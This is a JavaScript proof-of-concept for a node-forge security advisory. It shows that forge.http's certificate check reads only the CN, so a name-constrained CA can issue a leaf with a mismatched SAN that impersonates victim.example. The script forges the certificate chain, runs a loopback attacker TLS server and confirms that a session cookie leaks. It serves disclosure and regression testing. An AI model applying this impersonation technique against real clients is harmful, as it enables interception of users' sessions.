// Security Advisory PoC
//
// https://github.com/digitalbazaar/forge/security/advisories/GHSA-9qhm-wq3j-j774
//
// @advisory-echo
//
// Regression tests: tests/unit/http.js.
//
// Run: node tests/pocs/ghsa-9qhm-wq3j-j774.js [baseline|control]

'use strict';
// PoC for the forge.http default certificate verifier (lib/http.js,
// _defaultCertificateVerify): it compares the URL host with the leaf's subject
// CN only and never reads subjectAltName. Since 1.4.3, name-constraint checking
// (lib/x509.js, _getConstrainedNames) skips the CN when the leaf has a dNSName
// SAN, as OpenSSL does. So a CA limited to x.attacker.example can issue a leaf
// with SAN x.attacker.example (passes the constraint) and CN victim.example
// (passes forge.http's host check).
//
// Each arm is a full TLS 1.2 handshake through the real forge.tls stack over a
// loopback socket pair plugged into http.createClient's socketPool option. A
// forge.tls server plays the attacker and presents [leaf, constrained sub-CA].
//
//   node repro.js baseline   exits 0 when both attack arms are accepted
//   node repro.js control    exits 1 when both control arms are rejected
//
// Arms (each runs in its own child process, `node repro.js arm` + env):
//   baseline A  CN victim.example, SAN x.attacker.example, critical
//               nameConstraints, client holds a session cookie
//   baseline B  same leaf, nameConstraints marked non-critical
//   control  C  CN victim.example, no SAN (the CN is then checked against the
//               constraint)
//   control  D  CN mismatch.attacker.example, SAN x.attacker.example
var MODE = process.argv[2] || 'baseline';
if(MODE !== 'arm') {
  var cp = require('child_process');
  var ARMS = {
    baseline: [
      {label: 'A attack: CN victim.example, SAN x.attacker.example, critical nameConstraints, session cookie set',
        env: {LEAF_CN: 'victim.example', COOKIE: 'SECRET_CANARY_7f3a'}, expect: 'accept'},
      {label: 'B attack: same leaf, non-critical nameConstraints',
        env: {LEAF_CN: 'victim.example', NC_CRITICAL: '0'}, expect: 'accept'}
    ],
    control: [
      {label: 'C control: CN victim.example, no SAN',
        env: {LEAF_CN: 'victim.example', LEAF_SAN: 'none'}, expect: 'reject'},
      {label: 'D control: CN mismatch.attacker.example, SAN x.attacker.example',
        env: {LEAF_CN: 'mismatch.attacker.example'}, expect: 'reject'}
    ]
  }[MODE];
  if(!ARMS) { console.error('usage: node repro.js baseline|control'); process.exit(2); }
  console.log('node-forge ' + require('../../package.json').version + ', mode: ' + MODE);
  var asExpected = 0;
  ARMS.forEach(function(arm) {
    var r = cp.spawnSync(process.execPath, [__filename, 'arm'],
      {env: Object.assign({}, process.env, arm.env), encoding: 'utf8'});
    var line = (r.stdout || '').split('\n').filter(function(l) { return l.indexOf('RESULT ') === 0; })[0];
    var res = line ? JSON.parse(line.slice(7)) : {error: 'arm crashed: ' + (r.stderr || '').slice(0, 300)};
    console.log('');
    console.log(arm.label);
    console.log('  chain check (pki.verifyCertificateChain) accepted leaf: ' + res.chainCheckOk);
    console.log('  TLS connection established: ' + res.connected);
    console.log('  attacker response delivered to client: ' + JSON.stringify(res.body));
    console.log('  client error: ' + JSON.stringify(res.error));
    if(arm.env.COOKIE) {
      console.log('  request received by the attacker server: ' + JSON.stringify(res.serverReceived));
    }
    var accepted = res.connected === true && res.error === null &&
      typeof res.body === 'string' && res.body.indexOf('attacker-server-response') !== -1 &&
      (!arm.env.COOKIE || (res.serverReceived || '').indexOf('Cookie: session=' + arm.env.COOKIE) !== -1);
    var ok = arm.expect === 'accept' ? accepted : !accepted;
    if(ok) { asExpected++; }
    console.log('  => ' + (accepted ? 'ACCEPTED' : 'rejected'));
  });
  console.log('');
  if(MODE === 'baseline') {
    var happened = asExpected === ARMS.length;
    console.log(happened ? 'effect happened: forge.http accepted the attacker certificate for ' +
      'https://victim.example and sent it the session cookie' : 'effect absent');
    process.exit(happened ? 0 : 1);
  }
  var absent = asExpected === ARMS.length;
  console.log(absent ? 'effect absent: without the CN/SAN split the default verifier rejects' :
    'UNEXPECTED: a control arm was accepted');
  process.exit(absent ? 1 : 0);
}

// ------------------------------------------------------------- single arm
var serverReceived = '';
var forge = require('../../lib/forge.js');
// index.js's require chain: pki/tls plus the AES TLS cipher suites
require('../../lib/index.js');
require('../../lib/socket.js');
require('../../lib/tlssocket.js');
require('../../lib/http.js');

// ---------------------------------------------------------------- fake net
// A loopback pair of forge.net-compatible sockets.  http.createClient only
// needs a socketPool whose createSocket() returns an object with the
// documented forge.net socket API (connect/isConnected/send/receive/close/
// destroy plus the connected/data/closed/error handlers).  Sending on one
// side schedules the other side's handlers on the next tick, which keeps the
// synchronous forge.tls state machines interleaved safely.
function makeSocketPair() {
  var nextId = 0;
  function makeSocket() {
    return {
      id: ++nextId,
      connected: null,
      data: null,
      closed: null,
      error: null,
      buffer: forge.util.createBuffer(),
      _peer: null,
      _connectedFlag: false,
      _destroyed: false,
      isConnected: function() { return this._connectedFlag; },
      connect: function(options) {
        var self = this;
        // Loopback: connection always succeeds on the next tick.
        setImmediate(function() {
          self._connectedFlag = true;
          self.connected({id: self.id, type: 'connect', bytesAvailable: 0});
        });
      },
      send: function(data) {
        var self = this;
        if(this._destroyed || !this._peer) {
          return false;
        }
        // Deliver to the peer on the next tick.
        setImmediate(function() {
          if(!self._peer._destroyed) {
            self._peer.buffer.putBytes(data);
            self._peer.data({
              id: self._peer.id,
              type: 'socketData',
              bytesAvailable: self._peer.buffer.length()
            });
          }
        });
        return true;
      },
      receive: function(count) {
        if(count === 0) {
          return null;
        }
        if(count > this.buffer.length()) {
          throw new Error('loopback socket: receive of unavailable bytes');
        }
        return this.buffer.getBytes(count);
      },
      close: function() {
        var peer = this._peer;
        this._connectedFlag = false;
        if(peer && !peer._destroyed) {
          setImmediate(function() {
            if(peer.isConnected() || peer.buffer.length() === 0) {
              peer._connectedFlag = false;
              peer.closed({id: peer.id, type: 'close', bytesAvailable: 0});
            }
          });
        }
      },
      destroy: function() {
        this._destroyed = true;
        this._connectedFlag = false;
      }
    };
  }
  var a = makeSocket();
  var b = makeSocket();
  a._peer = b;
  b._peer = a;
  return [a, b];
}

// A socket pool with no flash API (the in-JavaScript case; http.js checks
// sp.flashApi !== null before using flash).
var socketPool = {
  flashApi: null,
  createSocket: function() {
    var pair = makeSocketPair();
    // The client gets one end; the fake server (via tls.createConnection
    // server:true) gets the other.
    serverSockets.push(pair[1]);
    return pair[0];
  }
};
var serverSockets = [];

// ------------------------------------------------------------------- certs
// Root CA (trust anchor), name-constrained subordinate CA
// (permitted dNSName: x.attacker.example), and the attacker's leaf with
// SAN dNSName=x.attacker.example and CN=victim.example.
var rootKey = forge.pki.rsa.generateKeyPair(2048);
var rootCert = forge.pki.createCertificate();
rootCert.publicKey = rootKey.publicKey;
rootCert.serialNumber = '01';
rootCert.validity.notBefore = new Date(Date.now() - 24 * 3600 * 1000);
rootCert.validity.notAfter = new Date(Date.now() + 365 * 24 * 3600 * 1000);
var rootAttrs = [
  {name: 'commonName', value: 'Test Root CA'},
  {name: 'organizationName', value: 'PoC'}
];
rootCert.setSubject(rootAttrs);
rootCert.setIssuer(rootAttrs);
rootCert.setExtensions([{name: 'basicConstraints', cA: true}]);
rootCert.sign(rootKey.privateKey);
var rootPem = forge.pki.certificateToPem(rootCert);

var subKey = forge.pki.rsa.generateKeyPair(2048);
var subCert = forge.pki.createCertificate();
subCert.publicKey = subKey.publicKey;
subCert.serialNumber = '02';
subCert.validity.notBefore = new Date(Date.now() - 24 * 3600 * 1000);
subCert.validity.notAfter = new Date(Date.now() + 365 * 24 * 3600 * 1000);
subCert.setSubject([
  {name: 'commonName', value: 'Constrained Sub CA'},
  {name: 'organizationName', value: 'PoC'}
]);
subCert.setIssuer(rootCert.subject.attributes);
subCert.setExtensions([
  {name: 'basicConstraints', cA: true},
  {
    // nameConstraints (2.5.29.30) with permitted dNSName x.attacker.example,
    // written as a raw extension (the supported way to add it, as the
    // upstream PoC for GHSA-3cc4-3294-vgjf does).
    id: '2.5.29.30',
    critical: process.env.NC_CRITICAL !== '0',
    value: forge.asn1.toDer(forge.asn1.create(
      forge.asn1.Class.UNIVERSAL, forge.asn1.Type.SEQUENCE, true, [
        // permittedSubtrees [0]
        forge.asn1.create(forge.asn1.Class.CONTEXT_SPECIFIC, 0, true, [
          forge.asn1.create(
            forge.asn1.Class.UNIVERSAL, forge.asn1.Type.SEQUENCE, true, [
              // base: dNSName [2]
              forge.asn1.create(
                forge.asn1.Class.CONTEXT_SPECIFIC, 2, false,
                'x.attacker.example')
            ])
        ])
      ])).getBytes()
  }
]);
subCert.sign(rootKey.privateKey);
var subPem = forge.pki.certificateToPem(subCert);

var leafKey = forge.pki.rsa.generateKeyPair(2048);
var leafCert = forge.pki.createCertificate();
leafCert.publicKey = leafKey.publicKey;
leafCert.serialNumber = '03';
leafCert.validity.notBefore = new Date(Date.now() - 24 * 3600 * 1000);
leafCert.validity.notAfter = new Date(Date.now() + 365 * 24 * 3600 * 1000);
// The leaf's CN and SAN come from the arm (LEAF_CN, LEAF_SAN; 'none' = no SAN).
// Everything else (CA hierarchy, constraint, fake server, URL) is the same in
// every arm.
var leafCn = process.env.LEAF_CN || 'victim.example';
leafCert.setSubject([
  {name: 'commonName', value: leafCn},
  {name: 'organizationName', value: 'PoC'}
]);
leafCert.setIssuer(subCert.subject.attributes);
leafCert.setExtensions(process.env.LEAF_SAN === 'none' ? [] : [{
  name: 'subjectAltName',
  altNames: [{type: 2, value: process.env.LEAF_SAN || 'x.attacker.example'}]
}]);
leafCert.sign(subKey.privateKey);

// Round-trip the chain through PEM/DER, the way a real handshake delivers
// it (a parsed certificate has its subject hash set, which the issuer
// matching in pki.verifyCertificateChain relies on).
var leafCert = forge.pki.certificateFromPem(forge.pki.certificateToPem(leafCert), true);
var subCert = forge.pki.certificateFromPem(forge.pki.certificateToPem(subCert), true);
var rootPem = forge.pki.certificateToPem(rootCert);
// PEM strings for the TLS server's certificate list (forge.tls sends
// certificate chains as PEM entries).
var leafPem = forge.pki.certificateToPem(leafCert);
var subPem = forge.pki.certificateToPem(subCert);

// The chain check on its own: for the attack leaf it passes (the SAN is inside
// x.attacker.example and the CN is not checked because a dNSName SAN exists).
var chainCheckOk = false;
try {
  forge.pki.verifyCertificateChain(
    forge.pki.createCaStore([rootPem]), [leafCert, subCert]);
  chainCheckOk = true;
} catch(ex) {
  chainCheckOk = false;
}


// -------------------------------------------------------- TLS fake server
// For each client socket the pool creates, run a forge.tls server on the
// other end presenting [leaf, sub] signed by leafKey.
function attachServer() {
  var s = serverSockets[serverSockets.length - 1];
  var server = forge.tls.createConnection({
    server: true,
    caStore: forge.pki.createCaStore([rootPem]),
    cipherSuites: [forge.tls.CipherSuites.TLS_RSA_WITH_AES_128_CBC_SHA],
    connected: function(c) {
      // Ignore initial application data from the client (if any).
    },
    tlsDataReady: function(c) {
      return s.send(c.tlsData.getBytes());
    },
    dataReady: function(c) {
      // Respond to any complete HTTP request with a fixed response.
      var req = c.data.getBytes(); serverReceived += req;
      if(req.indexOf('\r\n\r\n') !== -1) {
        var body = 'attacker-server-response';
        c.prepare(forge.util.encodeUtf8(
          'HTTP/1.0 200 OK\r\n' +
          'Content-Type: text/plain\r\n' +
          'Content-Length: ' + body.length + '\r\n' +
          'Connection: close\r\n' +
          '\r\n' + body));
      }
    },
    closed: function(c) {
      s.close();
    },
    error: function(c, e) {
      console.log('server TLS error: ' + e.message);
    },
    getCertificate: function(c, hints) {
      return [leafPem, subPem];
    },
    getPrivateKey: function(c, cert) {
      // tls.js expects a PEM string here (it calls privateKeyFromPem).
      return forge.pki.privateKeyToPem(leafKey.privateKey);
    }
  });
  // Give the raw socket the TLS server handlers.
  s.connected = function(e) { server.handshake(null); };
  s.data = function(e) {
    var got = s.buffer.getBytes();
    // The client's Certificate handshake message (an empty RFC 7230 list,
    // 3 zero bytes in a handshake record) was already consumed from
    // s.buffer by this read, so it is dropped here and never processed
    // by the server, which has no trust store for client certs.
    server.process(got);
  };
  s.closed = function(e) {
    server.close();
  };
  s.error = function(e) {
    console.log('server socket error: ' + e.message);
  };
}

// ------------------------------------------------------------ http client
// Reuse the pool the http client draws from, but attach the fake TLS server
// to every socket it creates.
var origCreateSocket = socketPool.createSocket.bind(socketPool);
socketPool.createSocket = function() {
  var sock = origCreateSocket();
  attachServer();
  return sock;
};

var hostname = 'victim.example';
var result = {
  connected: false,
  body: null,
  error: null
};

var client = forge.http.createClient({
  url: 'https://' + hostname + '/',
  socketPool: socketPool,
  // The client trusts the root CA that issued the name-constrained
  // subordinate CA (the finding's precondition).
  caCerts: [rootPem],
  // Default persistCookies uses flash storage; turn it off.
  persistCookies: false
});

// The application holds a session cookie for the victim host.
if(process.env.COOKIE) { client.setCookie({name: 'session', value: process.env.COOKIE, maxAge: 3600, secure: true}); }
var request = forge.http.createRequest({method: 'GET', path: '/'});
client.send({
  request: request,
  connected: function(e) {
    result.connected = true;
  },
  headerReady: function(e) {
    // Response header received.
  },
  bodyReady: function(e) {
    result.body = e.response.body ?
      e.response.body.toString() : '';
  },
  error: function(e) {
    result.error = e.message ||
      (e.response && e.response.message) || 'error';
  }
});


setTimeout(function() {
  console.log('RESULT ' + JSON.stringify({
    chainCheckOk: chainCheckOk,
    connected: result.connected,
    body: result.body,
    error: result.error,
    serverReceived: serverReceived
  }));
  process.exit(0);
}, 8000);
